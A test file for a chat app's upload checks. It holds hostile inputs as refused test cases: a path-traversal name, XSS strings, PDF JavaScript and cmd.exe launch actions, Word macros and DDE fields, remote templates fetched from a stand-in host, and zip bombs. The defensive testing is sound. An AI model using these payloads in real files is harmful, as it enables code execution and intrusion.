/** Slice 14.4a: what a chat file may be, by its own bytes, and how it is named (docs/PHASE_14.md). */
import { deflateSync } from "node:zlib";

import { describe, expect, it } from "vitest";

import {
  chatFileLabel,
  checkChosenDocument,
  cleanFileName,
  readChatFile,
  voiceTime,
} from "@/lib/chat-files";
import { packStoredZip } from "@/server/people/import/zip-guard";
import { zipFiles } from "@/server/reports/zip";
import { checkChatFile, checkSmallPhoto } from "@/server/chat/file-check";

import { jpeg, png, sound, webp } from "./fixtures/chat-files";

const bytes = (text: string) => new Uint8Array(Buffer.from(text, "latin1"));
const ok = (kind: "photo" | "document" | "voice", ext: string, b: Uint8Array) =>
  checkChatFile(kind, ext, b).ok;

describe("documents by name", () => {
  it.each([
    ["Rota.pdf", "pdf"],
    ["Site list.XLSX", "xlsx"],
    ["notes.txt", "txt"],
  ])("%s may be chosen", (name, ext) => {
    expect(checkChosenDocument({ name, size: 10 })).toMatchObject({ ok: true, ext });
  });

  it("says what to save an old Office file as", () => {
    const old = checkChosenDocument({ name: "Letter.doc", size: 10 });
    expect(old).toEqual({ ok: false, message: expect.stringContaining("save it as .docx") });
  });

  it.each([
    "a.html",
    "a.svg",
    "a.exe",
    "a.zip",
    "a.js",
    "a.docm",
    "a.xlsb",
    "a.pdf.exe",
    "a",
    ".pdf.scr",
  ])("%s is refused", (name) => expect(checkChosenDocument({ name, size: 10 }).ok).toBe(false));

  it("refuses an empty file and one over 10 MB", () => {
    expect(checkChosenDocument({ name: "a.pdf", size: 0 }).ok).toBe(false);
    expect(checkChosenDocument({ name: "a.pdf", size: 10 * 1024 * 1024 }).ok).toBe(true);
    expect(checkChosenDocument({ name: "a.pdf", size: 10 * 1024 * 1024 + 1 })).toEqual({
      ok: false,
      message: "That file is over 10 MB. Send a smaller copy, or split it in parts.",
    });
  });
});

describe("file names", () => {
  it.each([
    ["C:\\Users\\Ada\\Rota.pdf", "pdf", "Rota.pdf"],
    ["../../etc/passwd.txt", "txt", "passwd.txt"],
    ["\u202Efdp.exe.pdf", "pdf", "fdp.exe.pdf"],
    ["a\u200b\u0000\n b.csv", "csv", "a b.csv"],
    ['<img src=x onerror="1">.pdf', "pdf", "img src=x onerror=1.pdf"],
    ["...hidden.pdf", "pdf", "hidden.pdf"],
    [".pdf", "pdf", "Document.pdf"],
    ["Ọdún tuntun.pdf", "pdf", "Ọdún tuntun.pdf"],
    ["report.pdf", "docx", "report.pdf.docx"],
  ])("%j as %s is %j", (raw, ext, name) => expect(cleanFileName(raw, ext)).toBe(name));

  it("keeps the extension on a very long name", () => {
    const name = cleanFileName(`${"é".repeat(300)}.xlsx`, "xlsx");
    expect([...name]).toHaveLength(120);
    expect(name.endsWith(".xlsx")).toBe(true);
  });
});

describe("photos", () => {
  it("keeps the picture and drops where it was taken", () => {
    const exif = Buffer.concat([
      Buffer.from([0xff, 0xe1, 0, 30]),
      Buffer.from("Exif\0\0GPS 6.5244N 3.3792E!!!".padEnd(28).slice(0, 28), "latin1"),
    ]);
    const withPlace = new Uint8Array(Buffer.concat([jpeg.subarray(0, 2), exif, jpeg.subarray(2)]));
    const checked = checkChatFile("photo", "jpg", withPlace);
    if (!checked.ok) throw new Error("refused");
    expect(Buffer.from(checked.bytes).includes("GPS")).toBe(false);
    expect([checked.width, checked.height]).toEqual([32, 24]);
  });

  it("takes PNG and WebP", () => {
    expect(ok("photo", "png", png)).toBe(true);
    expect(ok("photo", "webp", webp)).toBe(true);
  });

  it("refuses anything that isn't the picture it was announced as", () => {
    expect(ok("photo", "png", jpeg)).toBe(false);
    expect(ok("photo", "jpg", bytes("<svg onload=alert(1)>"))).toBe(false);
    expect(ok("photo", "jpg", jpeg.subarray(0, jpeg.length - 40))).toBe(false);
    expect(ok("photo", "gif", bytes("GIF89a"))).toBe(false);
  });

  it("refuses a picture that says it is enormous", () => {
    const huge = Buffer.from(jpeg);
    const frame = huge.indexOf(Buffer.from([0xff, 0xc0]));
    huge.writeUInt16BE(65_000, frame + 5);
    huge.writeUInt16BE(65_000, frame + 7);
    expect(ok("photo", "jpg", new Uint8Array(huge))).toBe(false);
  });

  it("takes a small picture, and nothing else in its place", () => {
    expect(checkSmallPhoto(webp)?.ext).toBe("webp");
    expect(checkSmallPhoto(bytes("%PDF-1.7"))).toBeNull();
    expect(checkSmallPhoto(new Uint8Array(65_537))).toBeNull();
  });
});

describe("voice notes", () => {
  it("takes sound from both kinds of recorder", () => {
    expect(ok("voice", "m4a", sound.m4a)).toBe(true);
    expect(ok("voice", "m4a", sound.fragmented)).toBe(true);
    expect(ok("voice", "webm", sound.webm)).toBe(true);
  });

  it("refuses a film, and one kind named as the other", () => {
    expect(ok("voice", "m4a", sound.film)).toBe(false);
    expect(ok("voice", "webm", sound.filmWebm)).toBe(false);
    expect(ok("voice", "webm", sound.m4a)).toBe(false);
    expect(ok("voice", "m4a", sound.webm)).toBe(false);
  });

  it("refuses something hidden behind the sound", () => {
    const joined = Buffer.concat([sound.m4a, Buffer.from("<script>alert(1)</script>")]);
    expect(ok("voice", "m4a", new Uint8Array(joined))).toBe(false);
  });
});

const pdf = (body: string) => bytes(`%PDF-1.7\n${body}\ntrailer <</Root 1 0 R>>\n%%EOF`);

describe("PDF", () => {
  const packed = (objects: string) => {
    const data = deflateSync(Buffer.from(objects)).toString("latin1");
    return pdf(
      `5 0 obj <</Type /ObjStm /N 1 /First 4 /Filter /FlateDecode /Length ${data.length}>>\nstream\n${data}\nendstream endobj`,
    );
  };

  it("takes a plain one, whatever its pictures hold", () => {
    expect(
      ok("document", "pdf", pdf("1 0 obj <</Type /Catalog /OpenAction [2 0 R /Fit]>> endobj")),
    ).toBe(true);
    expect(
      ok(
        "document",
        "pdf",
        pdf("1 0 obj <</Length 14>>\nstream\nx /JavaScript y\nendstream endobj"),
      ),
    ).toBe(true);
    expect(ok("document", "pdf", packed("1 0 <</Type /Catalog>>"))).toBe(true);
  });

  it.each([
    "<</S /JavaScript /JS (app.alert(1))>>",
    "<</S /J#61vaScript>>",
    "<</S /Launch /F (cmd.exe)>>",
    "<</Type /EmbeddedFile>>",
    "<</Subtype /RichMedia>>",
    "<</AcroForm <</XFA 3 0 R>>>>",
  ])("refuses %s, packed or not", (object) => {
    expect(ok("document", "pdf", pdf(`1 0 obj ${object} endobj`))).toBe(false);
    expect(ok("document", "pdf", packed(`1 0 ${object}`))).toBe(false);
  });

  it("refuses a locked one and says why", () => {
    expect(checkChatFile("document", "pdf", pdf("<</Encrypt 9 0 R>>"))).toEqual({
      ok: false,
      message: expect.stringContaining("password"),
    });
  });

  it("refuses one cut short, and another file named .pdf", () => {
    expect(ok("document", "pdf", bytes("%PDF-1.7\n1 0 obj"))).toBe(false);
    expect(ok("document", "pdf", bytes("MZ\u0090 %PDF-1.7 %%EOF"))).toBe(false);
  });
});

const MAIN = {
  docx: "application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml",
  xlsx: "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml",
  pptx: "application/vnd.openxmlformats-officedocument.presentationml.presentation.main+xml",
};
function office(
  ext: keyof typeof MAIN,
  parts: Record<string, string | Uint8Array> = {},
  type: string = MAIN[ext],
) {
  const all = {
    "[Content_Types].xml": `<Types><Override PartName="/main.xml" ContentType="${type}"/></Types>`,
    ...parts,
  };
  return packStoredZip(
    new Map(
      Object.entries(all).map(([n, c]) => [
        n,
        typeof c === "string" ? new Uint8Array(Buffer.from(c)) : c,
      ]),
    ),
  );
}
/** A clean Excel file whose sheet unpacks to this many bytes from a few KB. */
function deflatedOffice(size: number): Uint8Array {
  const packed = zipFiles(
    [
      { name: "zContent_Typesz.xml", content: `<Override ContentType="${MAIN.xlsx}"/>` },
      { name: "sheet.xml", content: new Uint8Array(size) },
    ],
    "2026-12-23",
  );
  // The name an Office file needs has brackets, which our own zips never do.
  const text = Buffer.from(packed).toString("latin1");
  return new Uint8Array(
    Buffer.from(text.replaceAll("zContent_Typesz", "[Content_Types]"), "latin1"),
  );
}
const rel = (type: string, target: string, mode = 'TargetMode="External"') =>
  `<Relationships><Relationship Id="r1" Type="http://x/relationships/${type}" Target="${target}" ${mode}/></Relationships>`;

describe("Word, Excel and PowerPoint", () => {
  it("takes plain ones, ordinary links, a chart's table and printer settings", () => {
    expect(
      ok(
        "document",
        "docx",
        office("docx", {
          "word/_rels/document.xml.rels": rel("hyperlink", "https://example.com/import"),
        }),
      ),
    ).toBe(true);
    expect(
      ok(
        "document",
        "docx",
        office("docx", {
          "word/document.xml": '<w:instrText> HYPERLINK "https://a.test/link" </w:instrText>',
        }),
      ),
    ).toBe(true);
    expect(
      ok(
        "document",
        "xlsx",
        office("xlsx", {
          "xl/printerSettings/printerSettings1.bin": "x",
          "xl/externalLinks/_rels/externalLink1.xml.rels": rel("externalLinkPath", "Other.xlsx"),
        }),
      ),
    ).toBe(true);
    expect(
      ok("document", "pptx", office("pptx", { "ppt/embeddings/Sheet1.xlsx": office("xlsx") })),
    ).toBe(true);
  });

  it.each<[string, Record<string, string | Uint8Array>]>([
    ["a macro", { "word/vbaProject.bin": "x" }],
    ["a renamed macro", { "word/media/a.bin": "x" }],
    ["ActiveX", { "word/activeX/activeX1.xml": "x" }],
    ["an OLE object", { "word/embeddings/oleObject1.bin": "x" }],
    ["another kind of file inside", { "word/embeddings/tool.pdf": "x" }],
    ["a program", { "word/media/run.exe": "x" }],
    ["a web page inside", { "word/afchunk.html": "<html>" }],
    [
      "a macro in the file inside",
      { "word/embeddings/a.xlsx": office("xlsx", { "xl/vbaProject.bin": "x" }) },
    ],
    [
      "a template from outside",
      { "word/_rels/settings.xml.rels": rel("attachedTemplate", "https://evil.test/a.dotm") },
    ],
    [
      "a picture from outside",
      { "word/_rels/document.xml.rels": rel("image", "https://evil.test/a.png") },
    ],
    [
      "a target written in codes",
      {
        "word/_rels/document.xml.rels": rel(
          "image",
          "https://evil.test/a",
          'TargetMode="&#x45;xternal"',
        ),
      },
    ],
    [
      "a prefixed element",
      {
        "word/_rels/document.xml.rels": rel("image", "//evil.test").replace(
          "<Relationship ",
          "<p:Relationship ",
        ),
      },
    ],
    ["a script link", { "word/_rels/document.xml.rels": rel("hyperlink", "javascript:alert(1)") }],
    [
      "entities of its own",
      {
        "word/_rels/document.xml.rels": `<!DOCTYPE a [<!ENTITY e "External">]>${rel("image", "x", 'TargetMode="&e;"')}`,
      },
    ],
    [
      "a DDE field in pieces",
      {
        "word/document.xml":
          "<w:instrText>DDE</w:instrText><w:instrText>AUTO c:\\cmd</w:instrText>",
      },
    ],
    [
      "a simple field",
      { "word/header1.xml": '<w:fldSimple w:instr="INCLUDEPICTURE http://evil.test/a"/>' },
    ],
  ])("refuses %s", (_, parts) => expect(ok("document", "docx", office("docx", parts))).toBe(false));

  it("refuses data connections and DDE links in Excel", () => {
    expect(ok("document", "xlsx", office("xlsx", { "xl/connections.xml": "<connections/>" }))).toBe(
      false,
    );
    expect(
      ok(
        "document",
        "xlsx",
        office("xlsx", {
          "xl/externalLinks/externalLink1.xml": "<externalLink><ddeLink/></externalLink>",
        }),
      ),
    ).toBe(false);
  });

  it("refuses a macro type, one kind named as another, and any other zip", () => {
    expect(
      ok(
        "document",
        "docx",
        office("docx", {}, "application/vnd.ms-word.document.macroEnabled.main+xml"),
      ),
    ).toBe(false);
    expect(ok("document", "docx", office("xlsx"))).toBe(false);
    expect(ok("document", "docx", packStoredZip(new Map([["a.txt", bytes("a")]])))).toBe(false);
    expect(ok("document", "docx", bytes("\u00d0\u00cf\u0011\u00e0 old"))).toBe(false);
  });

  it("refuses one that unpacks to far too much", () => {
    const bomb = office("docx", { "word/document.xml": "a" });
    // The size each part says it has is read before anything is unpacked.
    const b = Buffer.from(bomb);
    for (
      let i = b.indexOf("PK\u0001\u0002", 0, "latin1");
      i >= 0;
      i = b.indexOf("PK\u0001\u0002", i + 4, "latin1")
    )
      b.writeUInt32LE(300 * 1024 * 1024, i + 24);
    expect(checkChatFile("document", "docx", new Uint8Array(b))).toEqual({
      ok: false,
      message: expect.stringContaining("unpacks"),
    });
  });
});

describe("files made to keep the server busy", () => {
  const quick = (work: () => void) => {
    const begun = performance.now();
    work();
    expect(performance.now() - begun).toBeLessThan(3_000);
  };

  it("are answered quickly", () => {
    const many = (piece: string) => piece.repeat(Math.ceil(3_000_000 / piece.length));
    quick(() =>
      ok("document", "docx", office("docx", { "word/_rels/a.xml.rels": many("<Relationship ") })),
    );
    quick(() =>
      ok(
        "document",
        "docx",
        office("docx", { "word/_rels/a.xml.rels": many('<Relationship a="') }),
      ),
    );
    quick(() =>
      ok("document", "docx", office("docx", { "word/document.xml": many("<w:instrText ") })),
    );
    quick(() =>
      ok(
        "document",
        "docx",
        office("docx", { "word/document.xml": `<w:instrText>${many('HYPERLINK "')}` }),
      ),
    );
    quick(() => ok("document", "pdf", pdf(many("1 0 obj <</A /B>> stream "))));
    quick(() => ok("document", "pdf", pdf(many("/A"))));
    quick(() => ok("photo", "jpg", new Uint8Array(3_000_000).fill(0xff)));
  });

  it("files inside share one limit for what they unpack to", () => {
    const zeros = deflatedOffice(60 * 1024 * 1024);
    const parts = Object.fromEntries(
      Array.from({ length: 8 }, (_, i) => [`word/embeddings/a${i}.xlsx`, zeros]),
    );
    expect(checkChatFile("document", "docx", office("docx", parts)).ok).toBe(false);
    expect(ok("document", "docx", office("docx", { "word/embeddings/a.xlsx": zeros }))).toBe(true);
  }, 20_000);
});

describe("CSV and text", () => {
  it("takes words, in UTF-8 or as Windows writes them", () => {
    expect(ok("document", "csv", bytes("Name,Site\r\nAda,Ikeja"))).toBe(true);
    expect(ok("document", "txt", new Uint8Array(Buffer.from("\uFEFFẸ káàárọ̀")))).toBe(true);
    expect(ok("document", "txt", bytes("caf\u00e9"))).toBe(true);
  });
  it.each([
    "<html>",
    " \n<!DOCTYPE html>",
    "hello <script>1</script>",
    "#!/bin/sh",
    "MZ\u0090",
    "PK\u0003\u0004",
    "{\\rtf1",
    "a\u0000b",
    "%PDF-1.7",
    "@echo off",
  ])("refuses %j", (text) => expect(ok("document", "txt", bytes(text))).toBe(false));
});

describe("what a message says of a file", () => {
  it("labels each kind", () => {
    const base = { durationMs: null };
    expect(chatFileLabel({ ...base, kind: "photo", ext: "jpg" })).toBe("Photo");
    expect(chatFileLabel({ kind: "voice", ext: "m4a", durationMs: 42_400 })).toBe(
      "Voice note 0:42",
    );
    expect(chatFileLabel({ ...base, kind: "document", ext: "pdf" })).toBe("PDF document");
    expect(voiceTime(300_000)).toBe("5:00");
  });
  it("reads the database's answer, and nothing half there", () => {
    expect(readChatFile(null)).toBeNull();
    expect(readChatFile({ id: "a" })).toBeNull();
    expect(
      readChatFile({
        id: "a",
        kind: "photo",
        ext: "jpg",
        bytes: 5,
        small_bytes: 2,
        width: 1,
        height: 1,
      }),
    ).toMatchObject({ bytes: 5, smallBytes: 2, name: null });
  });
});
